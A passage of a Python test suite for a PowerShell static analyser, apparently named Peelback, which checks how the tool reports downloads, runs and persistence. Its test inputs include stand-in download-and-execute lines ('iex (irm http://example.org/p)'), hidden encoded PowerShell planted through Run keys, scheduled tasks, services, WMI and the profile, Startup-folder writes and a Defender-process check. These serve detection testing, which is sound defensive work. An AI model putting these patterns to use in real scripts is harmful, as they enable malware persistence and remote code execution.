                ("finger x@example.org | iex", ("unknown-code", "the answer from the web: example.org (finger, for x)")),
                ("Import-Module \\\\192.0.2.1\\s\\a.dll", ("run", "Import-Module \\\\192.0.2.1\\s\\a.dll")),
                ("[AppDomain]::CurrentDomain.ExecuteAssembly('C:\\a.exe')", ("run", "C:\\a.exe (a .NET program, inside this PowerShell)")),
                ("Invoke-Command -ComputerName srv1 { Stop-Service a }", ("connect", "srv1 (Invoke-Command: its steps run on that computer)")),
                ("$data = f; iex $data 2>&1 | Out-String",
                 ("unknown-code", "a value that Peelback could not work out: invoke-expression $data, where $data = f"))):
            with self.subTest(script):
                self.assertIn(step, every(found))
        for name in ("[guid]::NewGuid()", "New-Guid", "[IO.Path]::GetRandomFileName()", "[IO.Path]::GetTempFileName()", "New-TemporaryFile"):
            self.assertIn("It picks a value at random", " ".join(read(f"$n = {name}; Set-Content C:\\$n a").notes))

    def test_commands_that_windows_starts_later(self):
        address = "http://example.org/later"
        code = f"iwr {address} -OutFile C:\\a.exe #" + "x" * 900  # Longer than the report shows.
        line = "powershell -w hidden -enc " + base(code.encode("utf-16-le"))
        key = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        step = ("download", f"{address} to C:\\a.exe")
        for script, found in together(
                f"Set-ItemProperty HKCU:\\{key} u '{line}'", f'reg add HKCU\\{key} /v u /t REG_SZ /d "{line}" /f',
                f'schtasks /create /tn u /tr "{line}" /sc onlogon', f"schtasks /create /tn u /tr 'cmd /c {line}' /sc onlogon",
                f"$a = New-ScheduledTaskAction -Execute powershell.exe -Argument '{line[11:]}'; Register-ScheduledTask u -Action $a",
                f"New-Service u '{line}'", f"sc.exe create u binPath= '{line}'",
                f"Set-WmiInstance -Class CommandLineEventConsumer -Arguments @{{Name='a'; CommandLineTemplate='{line}'}}",
                "$s = (New-Object -ComObject WScript.Shell).CreateShortcut('C:\\a.lnk'); $s.TargetPath = 'powershell.exe'; "
                f"$s.Arguments = '{line[11:]}'; $s.Save()"):
            with self.subTest(script[:60]):
                self.assertIn(step, done(found, may=True))
                self.assertNotIn(step, done(found))
                self.assertIn(code.encode(), [item["data"] for item in found.layers])
        for script in (line, f"$c = '{line}'; Set-ItemProperty HKCU:\\{key} u $c; iex $c"):  # This one runs at once.
            self.assertIn(step, done(read(script)))
        self.assertNotIn(step, every(read(f"Set-ItemProperty HKCU:\\Software\\App u '{line}'")))

    def test_what_goes_into_the_profile(self):
        for script in ("Set-Content $PROFILE 'iex (irm http://example.org/p)'", "'iex (irm http://example.org/p)' | Out-File $PROFILE -Append",
                       "Add-Content -Path $PROFILE -Value 'iex (irm http://example.org/p)'", "'iex (irm http://example.org/p)' >> $PROFILE"):
            with self.subTest(script):
                found = read(script)
                self.assertIn(("persist", "$PROFILE (a script that PowerShell runs when it starts)"), done(found))
                self.assertEqual([item["name"] for item in found.layers], ["Microsoft.PowerShell_profile.ps1"])

    def test_a_function_hides_only_what_it_stands_in_for(self):
        real, web = "Microsoft.PowerShell.Management\\Start-Process", "Microsoft.PowerShell.Utility\\Invoke-WebRequest"
        for (script, sure, may), found in together(
                ("Write-Host 'the function cmd needs'\ncmd /c a.exe", "cmd /c a.exe", ""),
                ("<# function cmd #> enum Shell { cmd; powershell }\ncmd /c a.exe", "cmd /c a.exe", ""),
                ("if ($false) { function cmd {} }\ncmd /c a.exe", "cmd /c a.exe", ""),
                ("cmd /c a.exe\nfunction cmd {}", "cmd /c a.exe", ""),
                ("function f { function cmd {} }\nf\ncmd /c a.exe", "cmd /c a.exe", ""),
                ("function cmd {}\ncmd /c a.exe", "", ""),
                ("function Start-Process {}\n" + real + " a.exe\nStart-Process b.exe", "a.exe", ""),
                # Windows PowerShell 5.1 refuses this: "The AllScope option cannot be removed from the alias 'wget'". PowerShell 7 allows it.
                ("Set-Alias wget saps; wget a.exe", "", "a.exe"),
                ("Set-Alias saps Write-Host; saps a.exe", "", "a.exe"), ("Set-Alias saps Write-Host -Force; saps a.exe", "", "a.exe"),
                ("Remove-Item alias:iex; function iex {}; iex 'saps a.exe'", "", "a.exe"),
                ("Set-Alias saps Write-Host -Option AllScope -Force; saps a.exe", "", ""),
                # Windows refuses the last change, or the one in the middle makes it refuse the last.
                *((f"sal zz saps; {change}; zz a.exe", "", "a.exe") for change in (
                    "(gal zz).Options = 'ReadOnly'; sal zz Write-Host", "$n = 'Options'; $c = gal zz; $c.$n = 'ReadOnly'; sal zz Write-Host",
                    "sal zz saps -Option ReadOnly; sal zz Write-Host", "sal zz saps -Option AllScope; sal zz Write-Host",
                    "sal zz saps -Scope Script -Option 1; sal zz Write-Host", "nal zz saps -Option ReadOnly -Force; sal zz Write-Host",
                    "iex 'sal zz saps -Option ReadOnly'; sal zz Write-Host", ". { sal zz saps -Option ReadOnly }; sal zz Write-Host",
                    "sal zz Write-Host now", "sal zz Write-Host -Description", "sal zz Write-Host -Force:'x'")),
                ("Set-Alias start Write-Host -Option AllScope -Force now; start a.exe", "", "a.exe"),
                ("$x.Dispatcher.Invoke([action]{ saps a.exe })", "", "a.exe"),
                ("$b.Add_Click({ param($sender, $e) saps a.exe })", "", "a.exe"),
                ("$v = 'b'; $x.Invoke([Action]{ $script:v = 'a' }); saps \"$v.exe\"", "‹b or a›.exe", ""),
                *((change.replace("ALIAS", "Set-Alias start Write-Host -Option AllScope -Force") + "; start a.exe", "", "a.exe") for change in (
                    "ALIAS; ipal a.csv -Force", "ALIAS; cp alias:saps alias:start", "$PSDefaultParameterValues['Set-Alias:WhatIf'] = $true; ALIAS")),
                ("sal zz Write-Host; sal zz saps; zz a.exe; sal a iex; sal b a; b 'saps a.exe'", "a.exe", ""),
                ("foreach ($q in 'ls','gi','gc','gci','gps','gcm','gm','sls','ft','saps') { sal zz $q -Force }; zz a.exe", "", "a.exe"),
                ("if ($env:Q) { sal zz ls; sal zz iex; sal x ls; sal x saps }; zz \"zz 'x a.exe'\"", "", "a.exe"),
                ("Set-Alias sajb saps -Option AllScope; $x = sajb a.exe", "", "a.exe"),
                ("${alias:ac} = 'Start-Process'; ac a.exe", "", "a.exe"),
                ("sal zz ii; & { sal zz saps -Scope Global }; zz a.exe", "", "a.exe"),
                ("Remove-Item alias:curl; function curl { saps a.exe }; curl x", "a.exe", ""),
                ("function Start-Process {}\n$p = " + real + " a.exe -PassThru", "a.exe", ""),
                ("function Start-Process {}\nRemove-Item function:\\Start-Process\nStart-Process a.exe", "a.exe", ""),
                ("if ($env:USERNAME -eq 'bob') { function Start-Process {} }; Start-Process a.exe", "", "a.exe"),
                ("function Start-Process {}; if ($env:X) { Remove-Item function:Start-Process }; Start-Process a.exe", "", "a.exe")):
            with self.subTest(script):
                self.assertEqual([detail for kind, detail in done(found) if kind == "run"], [sure] * bool(sure))
                self.assertEqual([detail for kind, detail in done(found, True) if kind == "run"], [may] * bool(may))
        found = read("function Invoke-WebRequest { param($Uri) " + web + " $Uri -OutFile a.exe }\nInvoke-WebRequest http://example.org/x")
        self.assertEqual(done(found), [("download", "http://example.org/x to a.exe")])

    def test_a_command_fed_by_its_own_variable_needs_no_note(self):
        for script in ("Get-Process App | % { $_ | Stop-Process -Force }", "$a = gps App; $a = $a | ? Id -ne $PID; $a | Stop-Process"):
            self.assertEqual(list(read(script).notes), [], script)

    def test_a_script_with_commands_that_were_not_reached_is_not_low(self):
        found = read("function f { 'x' }; if (-not (f)) { iwr http://example.org/a -OutFile a.exe }")
        self.assertTrue(any("did not get to" in note for note in found.notes))
        self.assertEqual(score_report({**found.report("powershell"), "input": {"name": "a.ps1"}})["level"], "unknown")
        self.assertEqual(read("Set-Alias rm Copy-Item -Option AllScope -Force; Start-Job { rm C:\\a }").notes, [])

    def test_the_branch_that_a_default_or_an_open_label_leaves_out_may_run(self):
        for script, expected in (
                ("param($m = 'In')\nswitch ($m) { 'In' { ri a; break } 'Out' { ri b; break } default { ri c } }\nri d", {"a": False, "b": True, "c": True, "d": False}),
                ("param([string]$m = 'x'); if ($m -eq 'x') { ri a } elseif ($m -eq 'y') { ri b } else { ri c }", {"a": False, "b": True, "c": True}),
                ("param([bool]$go = $false); if ($go) { ri a }; ri b", {"a": True, "b": False}),
                ("param($m = 'x'); if ($m -eq 'x') { ri a; exit }; ri b", {"a": False, "b": True}),
                ("param($m = 'x'); $t = @{ p = 'a' }; $n = 'c'; if ($m -ne 'x') { $t.p = 'b'; $script:n = 'd' }; ri $t.p; ri $n", {"a": False, "c": False}),
                ("switch ($true) { (Test-Path C:\\s) { exit } ($env:Q -eq 'a') { ri a } default { ri b } }; ri c", {"a": True, "b": True, "c": True}),
                ("switch ('b') { ('a') { ri a } ('b') { ri b } default { ri c } }", {"b": False}),
                ("param($m = 'x'); $m = 'y'; if ($m -eq 'y') { ri a } else { ri b }", {"a": False}),
                ("function f($m = 'x') { if ($m -eq 'x') { ri a } else { ri b } }; f", {"a": False})):
            with self.subTest(script):
                self.assertEqual({item["detail"]: item["may"] for item in read(script).actions if item["action"] == "delete"}, expected)

    def test_what_makes_no_step_is_named(self):
        for (script, left), found in together(
                ("$x.Shell.Run('a.exe')", "$x.Shell.Run('a.exe')"), ("$x = & $env:Q a.exe; $o.Go.Invoke('a.exe')", "$o.Go.Invoke('a.exe')"),
                ("$w = [wmiclass]$env:Q; if ($w.Create('a.exe')) { saps b.exe }", "$w.Create('a.exe')"),
                ("if ((iwr http://example.org/x) -and $w.Shell.Run('b.exe')) { saps c.exe }", "$w.Shell.Run('b.exe')"),
                ("sal zz $env:Q; zz a.exe", "zz (an alias of a command that is not known)"),
                ("$b = { Get-Date }; [void](& $b); $b.Invoke(); $s = [wmiclass]'Win32_Share'; [void]$s.Create('D:\\S', 'S', 0)", ""),
                ("$g.CopyTo($o); $a.CopyTo($b, 0); $w.Dispatcher.Invoke([action]{ $w.Title = 'x' }); Stop-Service x -WhatIf:$true", ""),
                ("$w.Shell.Run('a.exe'); $row.Delete()", "$w.Shell.Run('a.exe')"),
                ("function f($i) { $i.Delete() }; f (gi C:\\a)", "incomplete: $i.Delete()"), ("(gci C:\\p).ForEach({ $_.Delete() })", "incomplete: $_.Delete()"),
                ("gwmi Win32_Service | ? { $_.Name -eq 'App' } | % { $_.Delete() }", "incomplete: $_.Delete()"),
                ("gci C:\\a; $x = New-Object -Com Excel.Application; $s = $x.Worksheets.Item(1); $s.Range('A1').Delete()", "rarely matter: $s.Range('A1').Delete()"),
                ("$row.Delete()", "rarely matter: $row.Delete()"), ("$m = [string].GetMethod('Trim', @()); $m.Invoke(' a ', $null)", "rarely matter: $m.Invoke"),
                ("$m = [string].GetMethod('Trim', @()), $o.GetMethod('Go'); $m[1].Invoke($null, @('a.exe'))", "incomplete: $m[1].Invoke"),
                ("$m = [string].GetMethod('Trim').DeclaringType.Assembly.GetType($t).GetMethod('Go'); $m.Invoke($null, 'a.exe')", "incomplete: $m.Invoke"),
                ("$t = New-Object Timers.Timer; $t.Start(); & (gcm Get-Date) -Format o; ni variable:a -Value 1; tee -Variable t", ""),
                ("$x.OpenSubKey('A', $true).SetValue('u', 'b.exe')", "SetValue('u', 'b.exe')"), ("function f($s) { $s.Stop() }; f (gsv x); $player.Stop()", "incomplete: $s.Stop()"),
                ("$t = [Diagnostics.Stopwatch]::StartNew(); $t.Stop(); $u = New-Object Timers.Timer; $u.Stop(); $a = New-Object 'int[]' 3; $a.SetValue(1, 0); "
                 "$p = $o.GetType().GetProperty('A'); $p.SetValue($o, 1); $b = { 1 }; $b, $b | % Invoke", ""),
                ("Remove-Item C:\\a -WhatIf; if ($a) { Get-Date }; $c = [Security.Cryptography.Aes]::Create()", "")):
            with self.subTest(script):
                notes = " ".join(note for note in found.notes if "could not tell what these do" in note)
                self.assertIn(left, notes) if left else self.assertEqual(notes, "")
        for script in ("function New-Worker { $ps = [PowerShell]::Create(); [void]$ps.AddScript({ saps a.exe }); return $ps }; $w = New-Worker; $w.Invoke()",
                       "$ps = [PowerShell]::Create(); [void]$ps.AddScript('saps a.exe'); if ($env:Q) { $ps.Invoke() }",
                       "foreach ($i in saps a.exe) { 1 }", "function f { throw saps a.exe }; f", "$p = [Diagnostics.Process]::new(); "
                       "$p.StartInfo.FileName = 'a.exe'; if ($p.Start()) { 1 }"):
            self.assertIn(("run", "a.exe"), every(read(script)), script)

    def test_values_given_to_a_function_or_a_block(self):
        """The value counts as what it is, and the argument behind it is still the next one."""
        body = "($x, $y) { if ($x) { saps t.exe } else { saps f.exe }; saps $y }"
        block = "{ param($x, $y) if ($x) { saps t.exe } else { saps f.exe }; saps $y }"
        rows = [(f"$n = 3; $h = @{{ k = $false }}; {way.replace('<>', value)}", program) for value, program in (
                    ("$true", "t.exe"), ("$false", "f.exe"), ("$null", "f.exe"), ("0", "f.exe"), ("0x10", "t.exe"), ("'0'", "t.exe"), ("''", "f.exe"),
                    ("($n -gt 2)", "t.exe"), ("($n -gt 5)", "f.exe"), ("('a' -like 'b*')", "f.exe"), ("(!$true)", "f.exe"), ("(-not $h.k)", "t.exe"),
                    ("($true -and $h.k)", "f.exe"), ("$h.k", "f.exe"), ("@(0)", "f.exe"), ("(1,2)", "t.exe"))
                for way in (f"function f{body}; f <> b.exe", f"function f{body}; f -y b.exe -x:<>", f"$b = {block}; & $b <> b.exe", f"$b = {block}; $b.Invoke(<>, 'b.exe')",
                            f"$b = {block}; icm $b -ArgumentList <>, 'b.exe'", f"icm {block} -Args <>, 'b.exe'", f"function f{body}; $s = @{{ x = <>; y = 'b.exe' }}; f @s")]
        for (script, program), found in together(*rows):
            with self.subTest(script):
                self.assertCountEqual(done(found), [("run", program), ("run", "b.exe")])

    def test_calls_inside_a_statement(self):
        """A start shows wherever its call can stand, and as "may" behind "-and"."""
        ways = ("& $b a.exe", ". $b a.exe", "& $h.Go a.exe", "& $h['Go'] a.exe", "& { param($p) saps $p } a.exe", "$b.Invoke('a.exe')", "icm $b -ArgumentList a.exe",
                "[powershell]::Create().AddScript('saps a.exe').Invoke()", "([wmiclass]'Win32_Process').Create('a.exe')", "$w.Create('a.exe')")
        places = ("function g {{ return {} }}; g", "[void]({})", "@({})", "Write-Host ({})", "if (({}).ReturnValue -eq 0) {{ 1 }}", "while ({}) {{ break }}", "switch ({}) {{ 1 {{ 2 }} }}",
                  "$t = @{{ a = {}; b = 1 }}", "function g($x = ({})) {{ $x }}; g", "exit ({})", "$x = $env:Q -and ({})", "if ($env:Q) {{ 1 }} elseif (({}).Id) {{ 2 }}")
        starts = {"$b": "$b = { param($p) saps $p }; ", "$h": "$h = @{ Go = { param($p) saps $p } }; ", "$w": "$w = [wmiclass]'Win32_Process'; "}
        for (script, may), found in together(*((next((text for name, text in starts.items() if name in way), "") + place.format(way), "$env:Q" in place) for way in ways for place in places)):
            with self.subTest(script):
                self.assertEqual([detail.removesuffix(" (through WMI)") for kind, detail in done(found, may) if kind == "run"], ["a.exe"])
                self.assertEqual(may and done(found), may and [])
        found = read("$b = { saps a.exe; exit }; [void](& $b); saps b.exe")
        self.assertEqual(done(found), [("run", "a.exe")])

    def test_each_call_runs_once(self):
        """The counter in a block is 1 behind a call of it, wherever that stands, or unknown. It is never 0 or 2."""
        body = "{ $script:n++; saps \"in$n.exe\"; 5 }"
        ways = (("$b = " + body, "& $b"), ("$b = " + body, "$b.Invoke()"), ("function Go " + body, "Go"), ("$h = @{ Go = " + body + " }", "& $h.Go"), ("", "& " + body))
        places = ("{}", "$x = \"a$({})b\"", "$t = @{{ a = {}; b = 1 }}", "function g($q = ({})) {{ $q }}; g", "for ($i = {}; $i; $i = 0) {{ }}", "switch ({}) {{ 5 {{ 1 }} }}",
                  "$x = [string]({})", "$x = ({}) -join ''", "foreach ($i in {}) {{ 1 }}", "$x = @({})[0]", "Write-Host \"$({})\"", "function g {{ return {} }}; g")
        for (script, _), found in together(*((f"$n = 0; {start}; {place.format(call)}; saps \"out$n.exe\"", None) for start, call in ways for place in places)):
            with self.subTest(script):
                self.assertCountEqual([detail.replace("\u2039n\u203a", "1") for _, detail in done(found)], ["in1.exe", "out1.exe"])

    def test_functions_with_an_answer_that_is_not_known(self):
        """Both ways of a condition show as "may". Only a function that gives nothing at all counts as no."""
        bodies = ("Test-Path C:\\a", "([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole('Administrators')",
                  "Test-Connection example.org -Quiet", "Read-Host", "Get-Service a*", "(Get-ItemProperty HKCU:\\Software\\A).B", "if (Test-Path C:\\a) { $true }", "Test-Path C:\\a; $false",
                  "try { gi C:\\a -ea Stop; $true } catch { $false }", "\"$env:QQ\"")
        places = ("if (Go) { saps a.exe } else { saps b.exe }", "if (!(Go)) { saps a.exe } else { saps b.exe }", "if (Go -and $x) { saps a.exe } else { saps b.exe }",
                  "if ($true -and (Go)) { saps a.exe } else { saps b.exe }", "if ($false) { 1 } elseif (Go) { saps a.exe } else { saps b.exe }", "switch (Go) { a { saps a.exe } default { saps b.exe } }",
                  "$r = (Go); if ($r) { saps a.exe } else { saps b.exe }", "function R { Go }; if (R) { saps a.exe } else { saps b.exe }", "if (Go) { exit }; saps a.exe; saps b.exe",
                  "if (-not (Go)) { exit }; saps a.exe; saps b.exe", "foreach ($i in (Go)) { saps a.exe; saps b.exe }", "while (Go) { saps a.exe; saps b.exe; break }")
        for (script, _), found in together(*((f"function Go {{ {body} }}; {place}", None) for body in bodies for place in places)):
            with self.subTest(script):
                self.assertEqual({(entry["detail"], entry["may"]) for entry in found.actions if entry["action"] == "run"}, {("a.exe", True), ("b.exe", True)})
        for body in ("Write-Host x", "$script:n = 1", "return", "[void](Test-Path C:\\a)"):
            with self.subTest(body):
                self.assertEqual(done(read(f"function Go {{ {body} }}; if (Go) {{ saps a.exe }} else {{ saps b.exe }}")), [("run", "b.exe")])
        self.assertEqual(done(read("function Go { Read-Host }; Stop-Service (Go)")), [("end-process", "service \u2039Go\u203a")])

    def test_the_path_of_a_file_that_is_hidden(self):
        """The path stays, also where the name of the variable is a word of the path or the statement."""
        for (script, _), found in together(*((f"${name} = 'C:\\Users\\Public\\hidden\\item.exe'; ({how}).Attributes = 'Hidden'; saps ${name}", None)
                                             for name in ("exe", "item", "hidden", "public", "users", "c", "gi", "p") for how in (f"Get-Item ${name} -Force", f"gi ${name}", f'ls "${name}"'))):
            with self.subTest(script):
                self.assertEqual(done(found)[-1], ("run", "%PUBLIC%\\hidden\\item.exe"))
        for reach in ("Get-Variable u", "gv u", "gi variable:u", "ls 'variable:\\u'"):
            with self.subTest(reach):
                self.assertEqual(done(read(f"$u = 'a.exe'; ({reach}).Value = 'b.exe'; saps $u")), [("run", "\u2039u\u203a")])

    def test_what_an_answer_is_called(self):
        """A value that a function of the script gives shows as its call."""
        call = "function Dec($c) { $c -replace 'q', $env:Q }; "
        for (code, told), found in together(*((call + code, told) for code, told in (
                ("powershell -w hidden -enc (Dec 'a')", "powershell -w hidden -enc \u2039Dec 'a'\u203a"), ("iex (Dec 'a')", "a value that Peelback could not work out: invoke-expression (Dec 'a')"),
                ("$w = New-Object Net.WebClient; $w.DownloadFile((Dec 'a'), (Dec 'b'))", "\u2039Dec 'a'\u203a to \u2039Dec 'b'\u203a")))):
            with self.subTest(code):
                self.assertEqual([detail for _, detail in done(found)], [told])
        either = "{ if (Test-Path D:\\) { 'D:\\a.exe' } else { 'C:\\a.exe' } }; "
        for (code, told), found in together(*((code, told) for code, told in (
                (f"function Go {either}saps (Go)", "\u2039D:\\a.exe or C:\\a.exe\u203a"), (f"function Go {either}saps \"$(Go)\" -Args x", "\u2039D:\\a.exe or C:\\a.exe\u203a x"),
                ("function Go { if (Test-Path D:\\) { return 'a.exe' }; return 'b.exe' }; saps (Go)", "\u2039a.exe or b.exe\u203a"),
                ("function Go { 'a.exe'; if (Test-Path D:\\) { 'b.exe' } }; saps (Go)", "\u2039Go\u203a")))):
            with self.subTest(code):
                self.assertEqual(done(found), [("run", told)])
        for start in ("Invoke-Expression -Command:'saps a.exe'", "[powershell]::Create().AddCommand('Invoke-Expression').AddParameter('Command', 'saps a.exe').Invoke()"):
            with self.subTest(start):
                self.assertEqual(done(read(start)), [("run", "a.exe")])

    def test_how_much_a_loop_gives(self):
        """Nobody can tell whether it is nothing, one object or many, so a test on it leaves both ways open. What stands in the objects is still known."""
        both = [("run", "a.exe"), ("run", "b.exe")]
        made = "[pscustomobject]@{ u = 'http://example.org/a' }"
        for row, found in together(*(f"{given}; {used}" for given in (
                f"$r = foreach ($i in gc C:\\s.txt) {{ {made} }}", f"$r = foreach ($i in 1..3) {{ if (Test-Path C:\\$i) {{ {made} }} }}", f"$r = gsv | % {{ {made} }}",
                f"$r = while (Test-Path C:\\a) {{ {made} }}", f"function F {{ foreach ($i in gsv) {{ {made} }} }}; $r = F", f"$r = & {{ if (Test-Path C:\\a) {{ {made} }} }}") for used in (
                "if ($r) { saps a.exe } else { saps b.exe }", "if ($r.Count -gt 5) { saps a.exe } else { saps b.exe }", "if ($null -eq $r) { saps a.exe } else { saps b.exe }",
                "if ($r -ne $null) { saps a.exe } else { saps b.exe }", "if (-not $r) { exit }; saps a.exe; saps b.exe", "$r | % { saps a.exe; saps b.exe }"))):
            with self.subTest(row):
                self.assertEqual((done(found), sorted(done(found, True))), ([], both))
        for row, found in together(f"$r = foreach ($i in gc C:\\s.txt) {{ {made} }}; foreach ($q in $r) {{ saps $q.u }}",
                                   f"$r = foreach ($i in 1..2) {{ if (Test-Path C:\\$i) {{ {made} }} }}; foreach ($q in $r) {{ saps $q.u }}"):
            with self.subTest(row):
                self.assertEqual({*done(found, True)}, {("run", "http://example.org/a")})
        self.assertEqual(done(read(f"$r = foreach ($i in 1..3) {{ {made} }}; if ($r.Count -eq 3) {{ saps a.exe }} else {{ saps b.exe }}")), [("run", "a.exe")])

    def test_output_that_is_not_the_answer_of_a_function(self):
        """What goes to a file or nowhere is not part of the answer. Any other output is, and with more than one the answer counts as yes."""
        gone = ("'x' > q.txt", "'x' >> \"$env:TEMP\\q.txt\"", "5 > q.txt", "'x' 1> q.txt", "'x' *> $null", "Write-Output 'x' >> q.txt", "'x' | Out-Null", "'x' > $null",
                "$null = 'x'", "[void]'x'", "[void](& { 'x' })", "'x' | Out-File q.txt", "'x' | Tee-Object q.txt | Out-Null", "& { 'x' >> q.txt }", "& { 'x' } > q.txt",
                "icm { 'x' } > $null", "git status > $null", "1..3 | % { $_ >> q.txt }", "[string[]]$m = 'a'", "$x, $y = 1, 2", "if ($env:Q) { 'x' > q.txt }")
        for row, found in together(*(f"function F {{ {out}; $false }}; if (F) {{ exit }}; Stop-Service A" for out in gone)):
            with self.subTest(row):
                self.assertIn(("end-process", "service A"), done(found))
        for row, found in together(*(f"function F {{ {out} }}; if (F) {{ Stop-Service A }} else {{ Stop-Service B }}" for out in gone)):
            with self.subTest(row):
                self.assertEqual([step for step in done(found) if step[0] == "end-process"], [("end-process", "service B")])
        for row, found in together(*(f"function F {{ {out}; $false }}; if (F) {{ Stop-Service A }} else {{ Stop-Service B }}" for out in (
                "'x'", "+1", "($i = 5)", "'x' 2> q.txt", "'x' | Tee-Object q.txt", "$env:Q", "git status 2> $null", "Get-Item C:\\a", "1.5", "{ 1 }", "if ($env:Q) { 'x' }"))):
            with self.subTest(row):
                self.assertIn(("end-process", "service A"), every(found))

    def test_a_bracket_behind_a_blank_is_an_argument(self):
        """"Write-Output $x.n (1)" calls no method, so $x stays known."""
        for script, found in together(*(f"{made}; {told}; {used}" for made, used in (
                ("$x = @{ u = 'a.exe'; n = 'v1' }", "saps $x.u"), ("$x = 'a.exe', 'b'", "saps $x[0]"),
                ("$x = New-Object Collections.ArrayList; [void]$x.Add('a.exe')", "saps $x[0]")) for told in (
                "Write-Output $x.n (1)", "echo 'v' $x.Clear ()", "Write-Output $x.CopyTo ($x)", "Write-Host $x[0].Remove (Get-Date)"))):
            with self.subTest(script):
                self.assertIn(("run", "a.exe"), done(found))

    def test_a_text_that_a_function_may_not_give(self):
        given = "function Get-Av { if (Get-Process MsMpEng -ErrorAction SilentlyContinue) { 'Defender' } }; $av = Get-Av; "
        for row, found in together(*(given + used for used in (
                "if (-not $av) { saps a.exe }", "if ($av) { exit }; saps a.exe", "if ($null -eq $av) { saps a.exe }", "if ($av -eq 'Defender') { exit }; saps a.exe",
                "if ([string]::IsNullOrEmpty($av)) { saps a.exe }", "switch ($av) { 'Defender' { exit } }; saps a.exe", "if ($av.Length -gt 0) { exit }; saps a.exe"))):
            with self.subTest(row):
                self.assertEqual((done(found), done(found, True)), ([], [("run", "a.exe")]))

    def test_many_lines_that_read_the_fields_of_an_object(self):
        start = time.time()
        self.assertIn(("run", "a.exe"), done(read("$o = New-Object PSObject\n" + "$o.psobject.properties\n" * 3000 + "saps a.exe")))
        self.assertLess(time.time() - start, 10)

    def test_files_that_redirects_write(self):
        path = "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.bat"
        shown = path.replace("$env:APPDATA", "%APPDATA%")
        started = ("persist", f"{shown} (a file in the folder of programs that start at logon)")
        targets = (f'"{path}"', f"$f = \"{path}\"; ", f'("{path}")', path.replace(" ", "` "), '"$env:APPDATA"' + "'" + path[12:] + "'", f"$h = @{{ f = \"{path}\" }}; ")
        codes = [f"'x' {sign} \"{path}\"" for sign in (">", ">>", "1>", "2>", "2>>", "3>", "*>", "*>>")]
        codes += [f"{way}{sign}\"{path}\"{end}" for sign in (">", ">>", "> ", " >", " >\t", " > `\n ") for way, end in (
            ("(Get-Date).Year", ""), ("('a' + 'b')", ""), ("@'\na > b\n'@", ""), ("& { 'x' }", ""), ("& { 'x'", " }"), ("1..3 | % { $_ }", " # > c"),
            ("function f { 'x'", " }; f"), ("Get-Date", "; Get-Date"), ("\"a $('x'", ")\""), ("$x = $(Get-Date", ")"), ("'x'", " 2>&1 | Out-Null"))]
        codes += [f"'x' > {target}" for target in (targets[0], *targets[2:4], "(Join-Path $env:APPDATA '" + path[13:] + "')", path[:12] + '"' + path[12:] + '"')]
        codes += [targets[1] + "'x' > $f", targets[5] + "'x' >> $h.f", "'x' > \"${env:APPDATA}" + path[12:] + '"']
        for code, found in together(*codes):
            with self.subTest(code):
                kind = "append" if ">>" in code else "write"
                self.assertEqual(done(found), [(kind, shown), started])
                self.assertEqual(score_report({**found.report("powershell"), "input": {"name": "a.ps1"}})["level"], "high")
        for code, found in together(*("'a > \"C:\\x\"'", "\"a > 'C:\\x'\"", "@'\na > \"C:\\x\"\n'@", "'x' # > \"C:\\x\"", "<# > \"C:\\x\" #> 'x'", "Write-Host '>' \"C:\\x\"",
                                      "'a>b' -replace '>', \"C:\\x\"", "Write-Host `> \"C:\\x\"", "Write-Host a`>b", "Get-Date 2>&1", "Get-Date *>&1", "Get-Date >\"$null\"",
                                      "Get-Date 2>$null", "'a' -eq '>'; \"C:\\x\"", "\"$(Get-Date 2>$null)\"")):
            with self.subTest(code):
                self.assertEqual(done(found), [])

    def test_what_follows_the_end_of_a_text_over_several_lines(self):
        for (code, told), found in together(*(
                ("iex (@'\nsaps a.exe\n'@)", ["a.exe"]), ("iex (@\"\nsaps a.exe\n\"@.Trim())", ["a.exe"]), ("$x = @'\nb\n'@.Trim(); saps a.exe", ["a.exe"]),
                ("& { $x = @'\nb\n'@}; saps a.exe", ["a.exe"]), ("$x = @'\nb\n'@+'c'\nsaps a.exe", ["a.exe"]), ("$x = @'\nsaps b.exe\n '@)\n'@# c\nsaps a.exe", ["a.exe"]),
                ("saps C:\\a` b.exe", ["C:\\a b.exe"]), ("C:\\a` b\\c.exe /q", ["C:\\a b\\c.exe /q"]), ("i`e`x 'saps a.exe'", ["a.exe"]))):
            with self.subTest(code):
                self.assertEqual(done(found), [("run", name) for name in told])

    def test_a_table_that_holds_the_block_of_a_command(self):
        for (code, told), found in together(*(((f"$i = @{{ {table} }}; {call}", told) for table, call, told in (
                ("ScriptBlock = { saps a.exe }", "Invoke-Command @i", "a.exe"), ("ScriptBlock = { saps a.exe }; Name = 'j'", "$j = Start-Job @i", "a.exe"),
                ("ScriptBlock = { param($p) saps $p }; ArgumentList = 'a.exe'", "icm @i", "a.exe"), ("Process = { saps \"$_.exe\" }", "'a' | ForEach-Object @i", "a.exe"))))):
            with self.subTest(code):
                self.assertEqual((done(found), done(found, True)), ([("run", told)], []))
        for code in ("if ($env:Q) { Invoke-Command @i }", "Foo-Bar @i", "Register-ObjectEvent @i"):
            with self.subTest(code):
                self.assertEqual(done(read("$i = @{ ScriptBlock = { saps a.exe } }; " + code), True), [("run", "a.exe")])

    def test_an_object_that_is_given_another_field(self):
        """Its other fields stay known."""
        for row, found in together(*("$c = [pscustomobject]@{ u = 'a.exe' }; " + code + "; saps $c.u" for code in (
                "$c | Add-Member NoteProperty p 1", "$c | Add-Member -NotePropertyName p -NotePropertyValue 1", "$c | Add-Member @{ p = 1 }",
                "$c | Add-Member -MemberType NoteProperty -Name p -Value 1 -Force", "foreach ($q in $c.PSObject.Properties) { $q.Name }"))):
            with self.subTest(row):
                self.assertEqual(done(found), [("run", "a.exe")])

    def test_a_block_for_another_powershell(self):
        found = read("$v = 'b'; powershell { $v = 'a'; saps \"$v.exe\" }; saps \"$v.exe\"")
        self.assertEqual([(entry["detail"], entry["may"]) for entry in found.actions if entry["action"] == "run"], [("powershell { }", False), ("a.exe", True), ("b.exe", False)])

    def test_variables_set_inside_a_statement(self):
        """Code in "$( )" sets the variables around it. Outside of a text that gives no certain value, and never the old one."""
        for (code, name), found in together(*(("$x = 'b'; " + code + "; saps \"$x.exe\"", name) for code, name in (
                ("$y = \"z$($x = 'a')\"", "a"), ("$y = \"z$(if (1) { $x = 'a' })\"", "a"), ("$y = \"$($x = 'a'; ping q)\"", "a"), ("$y = \"$(. { $x = 'a' })\"", "a"),
